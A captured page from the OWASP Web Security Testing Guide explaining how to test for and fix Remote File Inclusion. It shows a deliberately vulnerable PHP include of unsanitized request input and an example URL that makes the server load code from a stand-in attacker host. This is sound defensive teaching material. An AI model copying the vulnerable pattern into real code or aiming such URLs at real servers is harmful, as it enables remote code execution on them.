# X119 - OWASP WSTG v4.2, WSTG-INPV-11.2 Testing for Remote File Inclusion
fetched 2026-12-10 00:19 EET from https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.2-Testing_for_Remote_File_Inclusion/

WSTG - v4.2 | OWASP Web Security Testing Guide

    Skip to main content
    Skip to bottom of page

        WSTG

    v4.2
    ▾
    Switch version

    Switch version

          Latest
          (No direct equivalent)

          v4.2
          (You are here)

          v4.1
          (Same page)

        Stable
        (Now points to v4.2)

  Search

        Focus

        Theme

         (opens in new window)

      OWASP Web Security Testing Guide

      An OWASP Flagship Project

    Web application security testing guidance.

    You're viewing the current stable version of the Web Security Testing Guide project.

        Contents

          ×

        Testing for Remote File Inclusion

Summary

The File Inclusion vulnerability allows an attacker to include a file, usually exploiting a “dynamic file inclusion” mechanisms implemented in the target application. The vulnerability occurs due to the use of user-supplied input without proper validation.

This can lead to something as outputting the contents of the file, but depending on the severity, it can also lead to:

  Code execution on the web server

  Code execution on the client-side such as JavaScript which can lead to other attacks such as cross site scripting (XSS)

  Denial of Service (DoS)

  Sensitive Information Disclosure

Remote File Inclusion (also known as RFI) is the process of including remote files through the exploiting of vulnerable inclusion procedures implemented in the application. This vulnerability occurs, for example, when a page receives, as input, the path to the file that has to be included and this input is not properly sanitized, allowing external URL to be injected. Although most examples point to vulnerable PHP scripts, we should keep in mind that it is also common in other technologies such as JSP, ASP and others.

How to Test

Since RFI occurs when paths passed to “include” statements are not properly sanitized, in a black-box testing approach, we should look for scripts which take filenames as parameters. Consider the following PHP example:

$incfile = $_REQUEST["file"];
include($incfile.".php");

In this example the path is extracted from the HTTP request and no input validation is done (for example, by checking the input against an allow list), so this snippet of code results vulnerable to this type of attack. Consider the following URL:

http://vulnerable_host/vuln_page.php?file=http://attacker_site/malicous_page

In this case the remote file is going to be included and any code contained in it is going to be run by the server.

Remediation

The most effective solution to eliminate file inclusion vulnerabilities is to avoid passing user-submitted input to any filesystem/framework API. If this is not possible the application can maintain an allow list of files, that may be included by the page, and then use an identifier (for example the index number) to access to the selected file. Any request containing an invalid identifier has to be rejected, in this way there is no attack surface for malicious users to manipulate the path.

References

  “Remote File Inclusion”

  Wikipedia: “Remote File Inclusion”

      Esc×
